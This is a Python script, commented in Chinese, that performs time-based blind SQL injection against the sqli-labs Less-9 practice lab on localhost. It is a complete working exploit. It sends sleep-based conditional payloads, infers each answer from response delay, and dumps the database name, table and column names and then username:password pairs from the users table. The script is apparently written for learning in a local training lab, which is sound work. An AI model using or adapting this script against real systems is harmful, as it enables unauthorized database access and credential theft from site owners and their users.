#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""sqli-labs Less-9 时间盲注脚本（仅用于本地靶场）

原理：本关 if/else 两个分支页面都显示 You are in...........，
页面文本永远分不出真假，只能靠响应耗时判断：
    1' and if((expr),sleep(0.15),0) --+
条件为真时执行 sleep(0.15) 产生延时，为假时立即返回。
每个字符仍用二分法问 7 次左右（可打印 ASCII 32~126）。

与 Less-8 脚本相比，只改了 BASE、cond() 的 payload 与判据；
length_of() / char_at() / dump() 完全复用。

运行：python3 Less-9-blind.py
"""
import time
import urllib.parse
import urllib.request

BASE = "http://localhost/sqli-labs/Less-9/?id="
DELAY = 0.15      # 条件为真时 sleep 的秒数
THRESHOLD = 0.08  # 单次请求耗时超过该值即判为“真”


def cond(expr):
    """发送 1' and if((expr),sleep(DELAY),0) --+，按耗时返回条件真假。"""
    payload = "1' and if((%s),sleep(%s),0) --+" % (expr, DELAY)
    url = BASE + urllib.parse.quote(payload, safe="+")
    t0 = time.perf_counter()
    with urllib.request.urlopen(url, timeout=15) as resp:
        resp.read()
    return time.perf_counter() - t0 >= THRESHOLD


def length_of(expr, max_len=1024):
    """二分猜 expr 的长度。"""
    lo, hi = 0, max_len
    while lo < hi:
        mid = (lo + hi) // 2
        if cond("length((%s))>%d" % (expr, mid)):
            lo = mid + 1
        else:
            hi = mid
    return lo


def char_at(expr, pos):
    """二分猜 expr 第 pos 个字符的 ASCII 码（32~126）。"""
    lo, hi = 32, 126
    while lo < hi:
        mid = (lo + hi) // 2
        if cond("ascii(substr((%s),%d,1))>%d" % (expr, pos, mid)):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)


def dump(expr):
    """先把整串长度问出来，再逐位问出每个字符。"""
    n = length_of(expr)
    out = "".join(char_at(expr, i) for i in range(1, n + 1))
    print("[%s]\n  -> %s" % (expr, out), flush=True)
    return out


if __name__ == "__main__":
    t0 = time.time()
    dump("database()")
    dump("select group_concat(table_name) from information_schema.tables where table_schema=database()")
    dump("select group_concat(column_name) from information_schema.columns where table_schema=database() and table_name='users'")
    dump("select group_concat(username,0x3a,password) from users")
    print("elapsed %.1fs" % (time.time() - t0))
